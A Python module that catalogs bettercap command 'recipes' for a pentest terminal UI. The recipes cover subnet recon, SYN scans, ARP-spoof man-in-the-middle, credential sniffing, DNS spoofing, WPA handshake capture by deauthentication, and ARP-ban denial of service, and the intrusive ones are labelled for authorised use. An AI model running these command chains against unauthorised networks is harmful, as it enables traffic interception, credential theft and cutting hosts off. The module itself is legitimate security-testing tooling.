"""The recipe / wizard catalog.

A *recipe* is a named, documented chain of bettercap commands for a common
workflow — the guided alternative to remembering module names and
`set module.option value` syntax. The TUI's quick-action keys fire a few of
these directly; the wizard catalog (`w`) exposes the fuller set, prompts for
whatever a recipe needs, and shows the exact commands before running them.

Keeping the catalog as plain data (no bettercap transport, no Textual widgets)
means it is trivial to read, test, and extend: add a `Recipe` to `CATALOG` and
it shows up in the wizard.
"""

from __future__ import annotations

from dataclasses import dataclass, field

# Danger levels drive the UI: SAFE recipes only observe; INTRUSIVE ones send
# traffic to / interfere with other hosts and must be confirmed before firing.
SAFE = "safe"
INTRUSIVE = "intrusive"


@dataclass(frozen=True)
class Param:
    """One value a recipe needs from the user before it can run.

    `from_host` prefills the field from the currently selected host when set to
    one of that host's attributes (e.g. "ip", "mac").
    """

    key: str
    label: str
    default: str = ""
    from_host: str | None = None


@dataclass(frozen=True)
class Recipe:
    id: str
    name: str
    category: str
    danger: str
    description: str
    steps: tuple[str, ...]
    params: tuple[Param, ...] = field(default_factory=tuple)
    needs_host: bool = False

    @property
    def intrusive(self) -> bool:
        return self.danger == INTRUSIVE

    def resolve(self, values: dict[str, str]) -> list[str]:
        """Return the concrete command list with `{param}` placeholders filled."""
        return [step.format(**values) for step in self.steps]


# ---- the catalog ----------------------------------------------------------
# Ordered roughly discovery -> active. Every INTRUSIVE recipe notes in its
# description that it touches other hosts; the wizard also gates them.
CATALOG: tuple[Recipe, ...] = (
    Recipe(
        id="lan_recon",
        name="LAN recon",
        category="Discovery",
        danger=SAFE,
        description=(
            "Actively probe the subnet and keep discovering hosts "
            "(net.probe + net.recon). Populates the Hosts panel."
        ),
        steps=("net.recon on", "net.probe on"),
    ),
    Recipe(
        id="port_scan",
        name="Port scan a host",
        category="Discovery",
        danger=INTRUSIVE,
        description=(
            "SYN-scan the selected host's common ports (1-10000). Sends probe "
            "packets to that host only."
        ),
        steps=("syn.scan {ip} 1 10000",),
        needs_host=True,
    ),
    Recipe(
        id="mitm_host",
        name="MITM a host",
        category="Man-in-the-middle",
        danger=INTRUSIVE,
        description=(
            "ARP-spoof the selected host so its traffic flows through you, then "
            "start the sniffer. Intercepts another host's traffic - authorised "
            "targets only."
        ),
        steps=(
            "set arp.spoof.fullduplex true",
            "set arp.spoof.targets {ip}",
            "arp.spoof on",
            "net.sniff on",
        ),
        needs_host=True,
    ),
    Recipe(
        id="sniff_creds",
        name="Sniff credentials",
        category="Man-in-the-middle",
        danger=INTRUSIVE,
        description=(
            "Run the sniffer with bettercap's credential parsers on, including "
            "local traffic. Pair with a MITM recipe to see another host's creds."
        ),
        steps=(
            "set net.sniff.local true",
            "set net.sniff.verbose false",
            "net.sniff on",
        ),
    ),
    Recipe(
        id="dns_spoof",
        name="DNS-spoof a host",
        category="Man-in-the-middle",
        danger=INTRUSIVE,
        description=(
            "Answer the selected host's lookups for a domain with an address of "
            "your choosing (requires MITM - this recipe also enables arp.spoof)."
        ),
        steps=(
            "set dns.spoof.domains {domain}",
            "set dns.spoof.address {address}",
            "set arp.spoof.targets {ip}",
            "arp.spoof on",
            "dns.spoof on",
        ),
        params=(
            Param("domain", "Domain to spoof", "example.com"),
            Param("address", "Redirect to IP", "127.0.0.1"),
        ),
        needs_host=True,
    ),
    Recipe(
        id="wifi_handshake",
        name="Capture WPA handshake",
        category="Wi-Fi",
        danger=INTRUSIVE,
        description=(
            "Start Wi-Fi recon, write handshakes to a file, and deauth the "
            "target AP's clients to force a re-handshake. Needs a monitor-mode "
            "interface. Authorised networks only."
        ),
        steps=(
            "set wifi.handshakes.file {file}",
            "wifi.recon on",
            "wifi.deauth {bssid}",
        ),
        params=(
            Param("bssid", "Target AP BSSID", "aa:bb:cc:dd:ee:ff"),
            Param("file", "Handshake file", "~/handshakes.pcap"),
        ),
    ),
    Recipe(
        id="arp_ban",
        name="Cut a host off (ARP ban)",
        category="Man-in-the-middle",
        danger=INTRUSIVE,
        description=(
            "ARP-ban the selected host: spoof its traffic but drop it instead of "
            "forwarding, knocking that host off the network. Denies service to "
            "another host — authorised targets only. Undo with 'Stop all'."
        ),
        steps=("set arp.spoof.targets {ip}", "arp.ban on"),
        needs_host=True,
    ),
    Recipe(
        id="sniff_filter",
        name="Sniff with a BPF filter",
        category="Man-in-the-middle",
        danger=INTRUSIVE,
        description=(
            "Run the sniffer limited to traffic matching a libpcap/BPF filter "
            "(e.g. 'tcp port 80'). Still captures other hosts' packets if you "
            "are MITM'ing them — authorised use only."
        ),
        steps=("set net.sniff.filter {filter}", "net.sniff on"),
        params=(Param("filter", "BPF filter", "tcp port 80 or tcp port 443"),),
    ),
    Recipe(
        id="wifi_recon",
        name="Wi-Fi recon",
        category="Wi-Fi",
        danger=SAFE,
        description=(
            "Start passive Wi-Fi scanning to discover access points and clients. "
            "Needs a monitor-mode interface. Observe only."
        ),
        steps=("wifi.recon on",),
    ),
    Recipe(
        id="stop_wifi",
        name="Stop Wi-Fi recon",
        category="Wi-Fi",
        danger=SAFE,
        description="Turn Wi-Fi recon back off.",
        steps=("wifi.recon off",),
    ),
    Recipe(
        id="stop_all",
        name="Stop all active attacks",
        category="Control",
        danger=SAFE,
        description=(
            "Turn off arp.spoof, arp.ban, dns.spoof and the sniffer, and clear "
            "the spoof target list. Leaves recon running."
        ),
        steps=(
            "arp.spoof off",
            "arp.ban off",
            "dns.spoof off",
            "net.sniff off",
            "set arp.spoof.targets",
        ),
    ),
)


def by_id(recipe_id: str) -> Recipe | None:
    return next((r for r in CATALOG if r.id == recipe_id), None)
